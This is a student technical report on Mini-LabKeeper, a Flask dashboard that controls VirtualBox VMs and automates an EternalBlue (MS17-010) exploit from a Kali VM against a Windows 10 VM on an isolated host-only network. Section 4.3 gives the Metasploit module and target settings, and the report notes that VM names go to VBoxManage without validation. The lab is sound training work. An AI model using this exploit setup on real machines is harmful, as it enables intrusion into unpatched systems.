# Technical Report: Mini-LabKeeper Architecture & Design

**Project**: Mini-LabKeeper - Flask Dashboard & Virtual Lab  
**Author**: Feriel  
**Date**: March 2026  
**Status**: Week 1 Foundation Complete  

---

## Executive Summary

This report documents the architecture, design decisions, and implementation details of the Mini-LabKeeper project—an educational cybersecurity lab that combines Flask web development with hands-on exploitation of the MS17-010 (EternalBlue) vulnerability.

The system enables automated orchestration of three isolated virtual machines (Windows 10, Kali Linux, Android-x86) through a responsive web dashboard, automating the complex workflow of vulnerability scanning, payload delivery, and exploitation logging.

---

## 1. Project Overview

### 1.1 Objectives
- **Educational**: Teach practical cybersecurity skills (virtualization, networking, exploitation)
- **Integration**: Demonstrate full-stack development (backend API, frontend UI, system automation)
- **Automation**: Replace manual exploitation steps with button clicks
- **Reproducibility**: Enable repeatable exploitation scenarios via snapshots

### 1.2 Scope
- Desktop-based virtual lab (not cloud)
- Single-user (no multi-user auth in MVP)
- Educational use only (security hardening deferred to v2)

### 1.3 Success Criteria
- Dashboard successfully controls 3 VMs
- MS17-010 exploitation automated and logged
- End-to-end workflow completable in <5 minutes
- Fully documented for knowledge transfer

---

## 2. Architecture

### 2.1 System Overview

```
┌─────────────────────────── Host Computer ──────────────────────┐
│                                                                 │
│  ┌─────────────────────────────────────────────────────────┐  │
│  │  Flask Application (http://127.0.0.1:5000)             │  │
│  │  ├── API Routes (REST)                                  │  │
│  │  │   ├── GET / (Dashboard HTML)                        │  │
│  │  │   ├── GET /api/status (JSON)                        │  │
│  │  │   ├── POST /vm/*/start (VBoxManage CLI)             │  │
│  │  │   ├── POST /vm/*/stop  (VBoxManage CLI)             │  │
│  │  │   ├── POST /lab/attack (subprocess runner)          │  │
│  │  │   └── GET /log (log viewer)                         │  │
│  │  │                                                       │  │
│  │  ├── Frontend (Jinja2 templates + Bootstrap 5)         │  │
│  │  │   ├── templates/base.html (layout)                  │  │
│  │  │   ├── templates/dashboard.html (main UI)            │  │
│  │  │   └── templates/logs.html (results viewer)          │  │
│  │  │                                                       │  │
│  │  └── State Management (JSON file)                       │  │
│  │      └── status.json                                    │  │
│  └─────────────────────────────────────────────────────────┘  │
│      ↓ (subprocess / VBoxManage calls)                         │
│  ┌─────────────────────────────────────────────────────────┐  │
│  │  VirtualBox 7.0  (Hypervisor)                           │  │
│  │  ├── VM: Windows10 (192.168.56.10) [4GB RAM]          │  │
│  │  ├── VM: Kali (192.168.56.20) [2GB RAM]                │  │
│  │  └── VM: Android (192.168.56.30) [1GB RAM]             │  │
│  └─────────────────────────────────────────────────────────┘  │
│      ↓ (Host-Only Network Layer)                               │
│  ┌─────────────────────────────────────────────────────────┐  │
│  │  Virtual Network: vboxnet0 (192.168.56.0/24)           │  │
│  │  No DHCP - All static IPs assigned                       │  │
│  │  Isolated from host network & internet (except NAT)     │  │
│  └─────────────────────────────────────────────────────────┘  │
│                                                                 │
└─────────────────────────────────────────────────────────────────┘
```

### 2.2 Component Responsibilities

| Component | Role | Technology |
|-----------|------|-----------|
| **Flask Backend** | VM orchestration, API routing | Python 3.12 + Flask 3.0 |
| **Web Frontend** | User dashboard & controls | Bootstrap 5 + Jinja2 |
| **VBoxManage CLI** | VM lifecycle management | VirtualBox native |
| **Shell Scripts** | Attack automation | Bash + Metasploit |
| **State Storage** | Persistence layer | JSON (status.json) |
| **Logging** | Attack output capture | Text files (logs/) |

---

## 3. Design Decisions

### 3.1 Why Flask (not Django)?

**Decision**: Use Flask 3.0 instead of Django

**Rationale**:
- Lightweight: Perfect for small single-file app (app.py ~300LOC)
- Learning curve: Easier for beginners than Django's complexity
- Flexibility: Better control over subprocess management
- Deployment: Faster to debug and restart

**Alternative rejected**: Django → Overkill for this scope, more setup overhead

---

### 3.2 Single-Process Subprocess Management

**Decision**: Use `subprocess.run()` blocking calls for Metasploit

**Rationale**:
- Simplicity: No need for Celery/async queue
- Correctness: Guarantees attack completes before returning
- Monitoring: Can capture full stdout/stderr easily
- Limitation: Can't run multiple attacks simultaneously (OK for single-user lab)

**Code Pattern**:
```python
result = subprocess.run(
    ['bash', 'scripts/run_attack.sh'],
    capture_output=True,
    text=True,
    timeout=300
)
```

**Alternative rejected**: Async execution with Celery → Adds complexity for single-user lab

---

### 3.3 JSON State Storage (vs SQLite)

**Decision**: Use `status.json` for all state (not a database)

**Rationale**:
- Transparency: Human-readable file format
- No dependencies: No need for database driver/setup
- Simplicity: Single file, easy to backup/restore
- Training: Students can inspect state easily

**Content**:
```json
{
  "vms": {...},
  "last_attack": {
    "date": "...",
    "success": true,
    "duration": 45.67
  }
}
```

**Limitation**: Not concurrent-safe (OK for single user)

**Future**: SQLite upgrade in v2 if needed

---

### 3.4 Host-Only Network (Not NAT)

**Decision**: Isolated Host-Only network for lab VMs

**Rationale**:
- **Safety**: VMs cannot access your real network
- **Isolation**: Prevents accidental malware spread
- **Simplicity**: No port mapping complexity
- **Education**: Teaches networking fundamentals

**Network Config**:
- **Host IP**: 192.168.56.1 (gateway)
- **Subnet**: 192.168.56.0/24 (253 usable IPs)
- **DHCP**: Disabled (all static IPs)
- **DNS**: Irrelevant (isolated lab)

**Diagram**:
```
┌─ Host Computer ─────────────────┐
│ Your network: 10.0.0.0/8        │
│ (Untouched - safe!)             │
│                                 │     ← Firewall boundary
│ Lab network: 192.168.56.0/24    │
│ ├ Host: 192.168.56.1            │
│ ├ Win10: 192.168.56.10          │
│ ├ Kali: 192.168.56.20           │
│ └ Android: 192.168.56.30        │
└─────────────────────────────────┘
```

---

### 3.5 VBoxManage CLI (Not VirtualBox API)

**Decision**: Control VMs via VBoxManage command-line tool

**Rationale**:
- Availability: Works on Windows/Mac/Linux without Python bindings
- Simplicity: Easy subprocess calls, no extra libraries
- Portability: Doesn't depend on VirtualBox Python API version
- Debugging: Can test commands manually before using in Flask

**Example**:
```bash
VBoxManage startvm Windows10 --type headless
VBoxManage controlvm Windows10 poweroff
VBoxManage showvminfo Windows10 --machinereadable
```

**Alternative rejected**: virtualbox Python library → More overhead, API version compatibility issues

---

## 4. Implementation Details

### 4.1 Flask Application Structure

```python
app = Flask(__name__)

# Route 1: Serve dashboard HTML
@app.route('/')
def dashboard():
    # Load status.json
    # Update VM states from VBoxManage
    # Render templates/dashboard.html

# Route 2: JSON API for polling
@app.route('/api/status')
def api_status():
    # Return current VM states as JSON
    # Called by JavaScript every 5 seconds

# Route 3: Start VM
@app.route('/vm/<name>/start', methods=['POST'])
def start_vm(name):
    # VBoxManage startvm <name> --type headless
    # Update status.json
    # Return JSON response

# Route 4: Stop VM
@app.route('/vm/<name>/stop', methods=['POST'])
def stop_vm(name):
    # VBoxManage controlvm <name> poweroff
    # Update status.json
    # Return JSON response

# Route 5: Execute attack
@app.route('/lab/attack', methods=['POST'])
def run_attack():
    # subprocess.run('./scripts/run_attack.sh')
    # Capture stdout → logs/latest.txt
    # Update status.json with attack metadata

# Route 6: View logs
@app.route('/log')
def view_logs():
    # Read logs/latest.txt
    # Render in templates/logs.html
```

### 4.2 Frontend Architecture

**Base Template** (`templates/base.html`):
- Bootstrap 5 styling
- Navigation bar
- Auto-refresh JavaScript (polls `/api/status` every 5 seconds)

**Dashboard** (`templates/dashboard.html`):
- VM status cards (Windows, Kali, Android)
- Start/Stop buttons with POST forms
- Attack control panel
- Last attack info display

**Logs** (`templates/logs.html`):
- `<pre>` tag for monospace output
- Download button for raw logs
- Auto-refresh every 10 seconds

**JavaScript Features**:
```javascript
// Auto-refresh VM status every 5 seconds
setInterval(() => {
  fetch('/api/status')
    .then(r => r.json())
    .then(data => {
      // Update status badges dynamically
      document.getElementById('status-Windows').textContent = 
        data.vms.Windows.status.toUpperCase();
    });
}, 5000);
```

### 4.3 Attack Automation Pipeline

**Flow**:
```
User clicks "Execute Attack Now"
    ↓
POST /lab/attack endpoint triggered
    ↓
Verify VMs are running
    ↓
subprocess.run(['bash', 'scripts/run_attack.sh'])
    ↓
run_attack.sh executes:
  msfconsole -q -r msf/ms17_010.rc
    ↓
ms17_010.rc contains:
  use exploit/windows/smb/ms17_010_eternalblue
  set RHOSTS 192.168.56.10
  set LHOST 192.168.56.20
  exploit
    ↓
Capture all output (stdout + stderr)
    ↓
Save to logs/latest.txt
    ↓
Update status.json with:
  - date (ISO8601 timestamp)
  - success (boolean)
  - duration (seconds)
    ↓
Return JSON response to Flask
    ↓
Dashboard displays "Attack executed"
    ↓
User clicks "View Logs" to see results
```

---

## 5. Security Considerations

### 5.1 Lab-Only (Not Production-Ready)

⚠️ **This is an educational lab, NOT production software**

Limitations:
- **No authentication** - Any user with access to Flask app can control VMs
- **No authorization** - No per-user permissions
- **No encryption** - HTTP only, not HTTPS
- **No input validation** - VM names passed directly to VBoxManage
- **Hardcoded IPs** - No configuration management

### 5.2 Security Hardening (Future v2)

```python
# Add input validation
VM_WHITELIST = ['Windows10', 'Kali', 'Android']

@app.route('/vm/<name>/start', methods=['POST'])
def start_vm(name):
    if name not in VM_WHITELIST:
        return jsonify({'error': 'Invalid VM'}), 400
    # Continue...

# Add API key authentication
@app.before_request
def check_auth():
    key = request.headers.get('X-API-Key')
    if key != os.getenv('API_KEY'):
        return jsonify({'error': 'Unauthorized'}), 401

# Add HTTPS
app.run(ssl_context=('cert.pem', 'key.pem'))
```

---

## 6. Known Limitations

### 6.1 Single-Machine Deployment
Only works on one computer with VirtualBox. Does not support:
- Remote VM control (no SSH backend)
- Cloud VM integration (AWS/Azure)
- Multiple lab setups

### 6.2 No Concurrent Attacks
Only one attack at a time. Subsequent requests wait/block.

### 6.3 Manual Snapshot Reset
Snapshots don't automatically revert. Must manually:
```bash
VBoxManage snapshot Windows10 restore Clean
```

Or implement auto-restore in future version.

### 6.4 No VM Persistence
Logs stored locally only. No backup/export feature yet.

---

## 7. Performance Characteristics

### Boot Times
| VM | Time | Notes |
|----|------|-------|
| Windows10 | 60-90 sec | SSD recommended |
| Kali | 30-45 sec | Faster than Windows |
| Android | 20-30 sec | Fastest |

### Attack Execution
- **Metasploit startup**: 5-10 seconds
- **Target scanning**: 5-10 seconds
- **Exploit delivery**: 20-30 seconds
- **Shell establishment**: 5-10 seconds
- **Total**: 35-60 seconds

### Resource Usage
- **Flask**: <50 MB RAM
- **VBoxManage**: <10 MB per call
- **Metasploit**: 200-400 MB on Kali

### Scalability
- Current design: Single user, single host
- Max VMs: Limited by available RAM (≤16 GB recommended)
- Concurrent attacks: 1 at a time

---

## 8. Future Enhancements (v2+)

### Phase 2 (Weeks 7-8)
- [ ] WebSocket real-time log streaming
- [ ] Snapshot auto-restore on VM stop
- [ ] Email notifications on attack completion
- [ ] Metrics dashboard (success rate, avg duration)
- [ ] Multiple attack templates (not just MS17-010)

### Phase 3 (Weeks 9-10)
- [ ] User authentication (basic auth or OAuth)
- [ ] Per-user VM quotas
- [ ] Attack scheduling (run at specific times)
- [ ] Database persistence (SQLite)
- [ ] RESTful API versioning (v1, v2)

### Phase 4 (v2.0)
- [ ] Docker container support
- [ ] AWS EC2 integration
- [ ] Multiple simultaneous attacks (Celery queue)
- [ ] HTTPS/SSL support
- [ ] Advanced logging (ELK stack integration)

---

## 9. Testing & Quality Assurance

### 9.1 Manual Testing Checklist

```
VM Management:
- [ ] Click Start Windows10 → Status changes to Running ✓
- [ ] Click Stop Windows10 → Status changes to Stopped ✓
- [ ] Disable VM → API returns "already running" error ✓
- [ ] Stop already-stopped VM → Returns error ✓

Network:
- [ ] ping 192.168.56.10 works from host ✓
- [ ] ping 192.168.56.1 works from VM ✓
- [ ] VMs can't access personal network ✓

Attack Execution:
- [ ] Both VMs must be running to attack ✓
- [ ] Attack button disabled if Windows stopped ✓
- [ ] Logs file created after attack ✓
- [ ] status.json updated with attack result ✓

Frontend:
- [ ] Dashboard loads without errors ✓
- [ ] Status badges update every 5 sec ✓
- [ ] Buttons are responsive ✓
- [ ] Logs auto-refresh every 10 sec ✓
```

### 9.2 Future: Automated Tests

```python
# tests/test_vm_control.py
import pytest
from app import app

@pytest.fixture
def client():
    app.config['TESTING'] = True
    return app.test_client()

def test_start_vm_success(client):
    response = client.post('/vm/Windows10/start')
    assert response.status_code == 200
    assert response.json['success'] == True

def test_start_vm_already_running(client):
    client.post('/vm/Windows10/start')
    response = client.post('/vm/Windows10/start')
    assert response.status_code == 400
```

---

## 10. Conclusion

Mini-LabKeeper demonstrates the integration of:
- **Full-stack web development** (Flask + Bootstrap)
- **System administration** (VirtualBox, network configuration)
- **Cybersecurity** (vulnerability exploitation, payload delivery)
- **DevOps** (automation, reproducibility, documentation)

The modular design allows future enhancements without major architectural changes.

---

**Document Status**: Initial v1.0  
**Last Updated**: 2026-03-26  
**Author**: Feriel  
**Reviewer**: [Pending]

---

## Appendices

### A. File Manifest
```
mini-labkeeper/
├── app.py                 # Flask application (main entry point)
├── requirements.txt       # Python dependencies
├── status.json           # State file
├── .gitignore
├── README.md             # User-facing overview
│
├── templates/
│   ├── base.html         # Bootstrap template base
│   ├── dashboard.html    # Main UI
│   └── logs.html         # Log viewer
│
├── scripts/
│   ├── create_vms.sh     # VM creation automation
│   └── run_attack.sh     # Metasploit kickoff
│
├── msf/
│   └── ms17_010.rc       # Metasploit resource script
│
├── logs/
│   ├── first_attack.txt  # Manual exploitation record
│   └── latest.txt        # Latest attack output
│
└── docs/
    ├── VBOX_SETUP.md     # VirtualBox installation guide
    ├── VM_CREATION.md    # VM setup steps
    ├── API_DOCUMENTATION.md
    ├── USER_GUIDE.md
    └── TECHNICAL_REPORT.md (this file)
```

### B. Command Reference

```bash
# Start Flask app
python app.py

# Start VM
curl -X POST http://127.0.0.1:5000/vm/Windows10/start

# Check VM status
VBoxManage showvminfo Windows10 --machinereadable

# View logs
tail -f logs/latest.txt

# Create snapshot
VBoxManage snapshot Windows10 take Clean

# Restore snapshot
VBoxManage snapshot Windows10 restore Clean
```

---

**End of Report**
